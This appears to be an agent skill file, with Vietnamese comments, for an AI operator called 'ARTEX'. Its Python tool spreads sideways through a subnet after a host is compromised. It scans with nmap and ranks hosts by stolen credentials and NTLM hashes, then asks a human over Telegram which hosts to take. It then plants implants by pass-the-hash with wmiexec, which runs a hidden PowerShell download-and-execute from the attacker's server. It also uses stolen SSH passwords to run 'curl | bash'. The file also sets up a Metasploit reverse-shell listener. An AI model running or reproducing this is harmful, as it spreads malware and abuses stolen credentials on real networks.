---
name: auto-spread
description: "Invoke this skill after gaining foothold on a host to semi-automatically spread to other machines in the same subnet. Scans the network, scores each target by exploitability (using credentials/hashes already collected), sends a Telegram list asking which hosts to spread to, waits for confirmation, then auto-deploys implants only on approved targets."
---

# auto-spread: semi-automatic lateral spread với operator confirmation

## Flow

```
Máy đang có shell (pivot host)
  │
  ├─ 1. Scan subnet → tìm live hosts
  ├─ 2. Score từng host (SMB? hashes đang có? vuln service?)
  ├─ 3. Telegram: "Tìm thấy X targets — chọn số nào để spread?"
  │        Bi reply: "1,3" hoặc "all" hoặc "skip"
  ├─ 4. Deploy implant lên hosts được chọn
  └─ 5. Báo session mới về dashboard
```

---

## Script chính

```python
#!/usr/bin/env python3
"""auto-spread.py — semi-automatic lateral spread with Telegram confirmation"""
import subprocess, json, time, requests, datetime, os, threading

CFG      = json.load(open("/workspace/monitor/config.json"))
TG_TOKEN = CFG["telegram_token"]
TG_CHAT  = CFG["telegram_chat_id"]
LHOST    = subprocess.check_output("ip route get 1 | awk '{print $7}' | head -1",
                                    shell=True).decode().strip()
LPORT    = "8889"

os.makedirs("/workspace/spread", exist_ok=True)

# ── Telegram helpers ──────────────────────────────────────────────

def tg_send(msg):
    r = requests.post(
        f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage",
        json={"chat_id": TG_CHAT, "text": msg, "parse_mode": "Markdown"},
        timeout=10
    )
    return r.json().get("result", {}).get("message_id")

def tg_wait_reply(prompt_msg_id, timeout=300):
    """Poll Telegram for a reply to our message, return text or None"""
    deadline = time.time() + timeout
    last_update = 0
    
    while time.time() < deadline:
        try:
            r = requests.get(
                f"https://api.telegram.org/bot{TG_TOKEN}/getUpdates",
                params={"offset": last_update + 1, "timeout": 10},
                timeout=15
            )
            updates = r.json().get("result", [])
            for upd in updates:
                last_update = upd["update_id"]
                msg = upd.get("message", {})
                # Accept any reply in the same chat
                if str(msg.get("chat", {}).get("id", "")) == str(TG_CHAT):
                    text = msg.get("text", "").strip().lower()
                    return text
        except:
            pass
        time.sleep(3)
    return None

# ── Step 1: Scan subnet ───────────────────────────────────────────

def get_current_subnet():
    """Lấy subnet từ session hiện tại"""
    try:
        out = subprocess.check_output(
            "ip addr show | grep 'inet ' | grep -v '127.0.0.1' | awk '{print $2}' | head -1",
            shell=True).decode().strip()
        return out  # e.g. 10.0.0.5/24
    except:
        return None

def scan_subnet(subnet):
    """nmap scan nhanh — chỉ top ports"""
    print(f"[*] Scanning {subnet}...")
    result = subprocess.run(
        ["nmap", "-sT", "-Pn", "-p", "22,135,139,445,3389,5985,8080",
         "--open", "-T4", "-oG", "/workspace/spread/scan.txt", subnet],
        capture_output=True, timeout=120
    )
    
    hosts = []
    for line in open("/workspace/spread/scan.txt"):
        if "Host:" in line and "Status: Up" not in line:
            parts = line.split()
            ip = parts[1]
            ports_str = line
            open_ports = []
            for svc in ["22/open", "445/open", "3389/open", "5985/open", "135/open"]:
                if svc in ports_str:
                    open_ports.append(svc.split("/")[0])
            if open_ports:
                hosts.append({"ip": ip, "ports": open_ports})
    
    return hosts

# ── Step 2: Score targets ─────────────────────────────────────────

def score_host(host):
    """Tính điểm exploitability dựa trên ports + creds có sẵn"""
    score = 0
    reasons = []
    ip = host["ip"]
    ports = host["ports"]
    
    # Port scoring
    if "445" in ports:
        score += 30
        reasons.append("SMB")
    if "3389" in ports:
        score += 20
        reasons.append("RDP")
    if "5985" in ports:
        score += 25
        reasons.append("WinRM")
    if "22" in ports:
        score += 20
        reasons.append("SSH")
    
    # Check if we have matching credentials
    cred_files = [
        "/workspace/creds/pth-success.txt",
        "/workspace/creds/m365-creds.txt",
        "/workspace/creds/ssh-valid.txt",
    ]
    for cf in cred_files:
        if os.path.exists(cf) and ip in open(cf).read():
            score += 50
            reasons.append("HAS_CREDS")
            break
    
    # Check if we have NTLM hashes (can PtH)
    hash_file = "/workspace/creds/domain-hashes.ntds"
    if os.path.exists(hash_file) and os.path.getsize(hash_file) > 0:
        score += 40
        reasons.append("NTLM_HASHES")
    
    # SMB signing disabled = relay possible
    signing_file = "/workspace/net/no-signing.txt"
    if os.path.exists(signing_file) and ip in open(signing_file).read():
        score += 35
        reasons.append("NO_SMB_SIGNING")
    
    # Skip current machine and known dead hosts
    skip_file = "/workspace/spread/done.txt"
    if os.path.exists(skip_file) and ip in open(skip_file).read():
        return 0, ["ALREADY_DONE"]
    
    return score, reasons

# ── Step 3: Telegram confirmation ────────────────────────────────

def ask_operator(targets):
    """Gửi danh sách target, chờ operator confirm"""
    if not targets:
        tg_send("🔍 *Auto-Spread*: Scan xong — không tìm thấy target mới.")
        return []
    
    lines = ["🌐 *Auto-Spread — Target Discovery*\n"]
    for i, t in enumerate(targets):
        bars = "█" * (t["score"] // 10) + "░" * (10 - t["score"] // 10)
        lines.append(
            f"`{i+1}.` `{t['ip']:15}` [{bars}] {t['score']}pts\n"
            f"     Ports: {', '.join(t['ports'])} | {', '.join(t['reasons'])}"
        )
    
    lines += [
        "",
        "Reply với số để spread:",
        "`1,3` → spread sang host 1 và 3",
        "`all` → tất cả",
        "`top3` → 3 host điểm cao nhất",
        "`skip` → bỏ qua",
    ]
    
    tg_send("\n".join(lines))
    print("[*] Waiting for operator confirmation (5 min timeout)...")
    
    reply = tg_wait_reply(timeout=300)
    
    if not reply or reply == "skip":
        tg_send("⏭ Skipped.")
        return []
    
    if reply == "all":
        return targets
    
    if reply == "top3":
        return sorted(targets, key=lambda x: -x["score"])[:3]
    
    # Parse "1,3,5"
    try:
        indices = [int(x.strip()) - 1 for x in reply.split(",")]
        selected = [targets[i] for i in indices if 0 <= i < len(targets)]
        return selected
    except:
        tg_send(f"❓ Không hiểu reply: `{reply}` — skip")
        return []

# ── Step 4: Deploy implant ────────────────────────────────────────

def deploy_implant(host):
    """Auto-deploy implant lên target host"""
    ip = host["ip"]
    ports = host["ports"]
    methods_tried = []
    
    print(f"\n[*] Deploying to {ip}...")
    
    # Method 1: SMB PsExec với NTLM hash (nếu có)
    if "445" in ports:
        hash_file = "/workspace/creds/domain-hashes.ntds"
        if os.path.exists(hash_file):
            # Lấy hash đầu tiên có thể dùng (thường administrator)
            for line in open(hash_file):
                if "administrator" in line.lower() and ":::" in line:
                    parts = line.strip().split(":")
                    if len(parts) >= 4 and parts[3] and parts[3] != "31d6cfe0d16ae931b73c59d7e0c089c0":
                        ntlm = parts[3]
                        lm   = "aad3b435b51404eeaad3b435b51404ee"
                        
                        # Test PtH
                        result = subprocess.run([
                            "python3", "-m", "impacket.examples.wmiexec",
                            f"DOMAIN/administrator@{ip}",
                            "-hashes", f"{lm}:{ntlm}",
                            "whoami"
                        ], capture_output=True, text=True, timeout=15)
                        
                        if "administrator" in result.stdout.lower() or \
                           "system" in result.stdout.lower():
                            # Thành công → upload và run implant
                            ps1_cmd = (
                                f"powershell -ep bypass -w hidden -c "
                                f"\"IEX(New-Object Net.WebClient)"
                                f".DownloadString('http://{LHOST}:8080/update.ps1')\""
                            )
                            subprocess.run([
                                "python3", "-m", "impacket.examples.wmiexec",
                                f"DOMAIN/administrator@{ip}",
                                "-hashes", f"{lm}:{ntlm}",
                                ps1_cmd
                            ], capture_output=True, timeout=20)
                            
                            methods_tried.append(f"PtH-WmiExec({ip})")
                            break
    
    # Method 2: SSH với found credentials
    if "22" in ports:
        ssh_file = "/workspace/creds/ssh-valid.txt"
        if os.path.exists(ssh_file):
            for line in open(ssh_file):
                if ":" in line:
                    cred_parts = line.strip().split(":")
                    if len(cred_parts) >= 2:
                        u, p = cred_parts[0], cred_parts[1]
                        result = subprocess.run([
                            "sshpass", "-p", p,
                            "ssh", "-o", "StrictHostKeyChecking=no",
                            "-o", "ConnectTimeout=5",
                            f"{u}@{ip}",
                            f"curl -s http://{LHOST}:8080/update.sh | bash"
                        ], capture_output=True, timeout=15)
                        if result.returncode == 0:
                            methods_tried.append(f"SSH-creds({ip})")
                            break
    
    # Method 3: WinRM với found credentials
    if "5985" in ports:
        pass  # evil-winrm integration nếu cần
    
    return methods_tried

# ── Main ──────────────────────────────────────────────────────────

def run_spread(session_id=None, subnet=None):
    tg_send(f"🔄 *Auto-Spread started*\nSession: `{session_id or 'current'}`\nSubnet: `{subnet or 'auto-detect'}`")
    
    # Step 1: Detect subnet
    if not subnet:
        subnet_cidr = get_current_subnet()
        if not subnet_cidr:
            tg_send("❌ Cannot detect subnet — provide manually")
            return
        # Convert 10.0.0.5/24 → 10.0.0.0/24
        import ipaddress
        net = ipaddress.ip_interface(subnet_cidr).network
        subnet = str(net)
    
    # Step 2: Scan
    hosts = scan_subnet(subnet)
    tg_send(f"[*] Found {len(hosts)} hosts with open ports")
    
    # Step 3: Score
    targets = []
    for h in hosts:
        score, reasons = score_host(h)
        if score > 0:
            targets.append({**h, "score": score, "reasons": reasons})
    
    targets = sorted(targets, key=lambda x: -x["score"])
    
    # Step 4: Ask operator
    selected = ask_operator(targets)
    
    if not selected:
        return
    
    tg_send(f"✅ Spreading to {len(selected)} hosts...")
    
    # Step 5: Deploy
    success = []
    for host in selected:
        methods = deploy_implant(host)
        
        # Mark as done
        with open("/workspace/spread/done.txt", "a") as f:
            f.write(host["ip"] + "\n")
        
        status = "✅" if methods else "❌"
        tg_send(f"{status} `{host['ip']}` — {', '.join(methods) if methods else 'all methods failed'}")
        
        if methods:
            success.append(host["ip"])
        
        time.sleep(2)  # small delay between hosts
    
    tg_send(
        f"🏁 *Spread complete*\n"
        f"Attempted: {len(selected)}\n"
        f"Success: {len(success)}\n"
        f"Hosts: {', '.join(success) if success else 'none'}\n\n"
        f"Check session-monitor for new callbacks."
    )
    
    return success

if __name__ == "__main__":
    import sys
    subnet = sys.argv[1] if len(sys.argv) > 1 else None
    run_spread(subnet=subnet)
```

---

## Chạy auto-spread

```bash
# Lưu script
cp auto-spread.py /workspace/spread/auto-spread.py

# Đảm bảo payload server đang chạy
python3 -m http.server 8080 --directory /workspace/payloads/ &

# Đảm bảo listener đang chờ callback
msf-exec "use exploit/multi/handler; \
  set PAYLOAD windows/x64/meterpreter/reverse_tcp; \
  set LHOST 0.0.0.0; set LPORT 8889; \
  set ExitOnSession false; run -j"

# Chạy spread trên subnet cụ thể
python3 /workspace/spread/auto-spread.py 10.0.0.0/24

# Hoặc để tự detect subnet
python3 /workspace/spread/auto-spread.py
```

---

## Telegram flow thực tế

```
ARTEX gửi:
  🌐 Auto-Spread — Target Discovery

  1. 10.0.0.5    [████████░░] 85pts
     Ports: 445, 3389 | SMB, NTLM_HASHES, NO_SMB_SIGNING
  
  2. 10.0.0.12   [██████░░░░] 60pts
     Ports: 22, 5985 | SSH, WinRM
  
  3. 10.0.0.20   [████░░░░░░] 40pts
     Ports: 445 | SMB

  Reply với số: "1,2" / "all" / "top3" / "skip"

Bi reply: "1,2"

ARTEX:
  ✅ Đang spread sang 2 hosts...
  ✅ 10.0.0.5  — PtH-WmiExec(10.0.0.5)
  ✅ 10.0.0.12 — SSH-creds(10.0.0.12)
  🏁 Spread complete: 2/2 success

(session-monitor alert ngay khi callback về)
  🎯 NEW SESSION — Host: FILESERVER01, Remote: 10.0.0.5
  🎯 NEW SESSION — Host: DEVBOX, Remote: 10.0.0.12
```

---

## Scoring guide

| Điểm | Nghĩa |
|------|-------|
| 80+ | Gần chắc vào được — ưu tiên |
| 50-79 | Khả năng cao — nên thử |
| 20-49 | Có thể — tùy tình huống |
| <20 | Khó — bỏ qua trừ khi cần |

| Bonus điểm | Điểm |
|------------|------|
| Có NTLM hash | +40 |
| HAS_CREDS khớp IP | +50 |
| SMB signing tắt | +35 |
| Port 445 (SMB) | +30 |
| Port 5985 (WinRM) | +25 |
| Port 3389 (RDP) | +20 |
| Port 22 (SSH) | +20 |
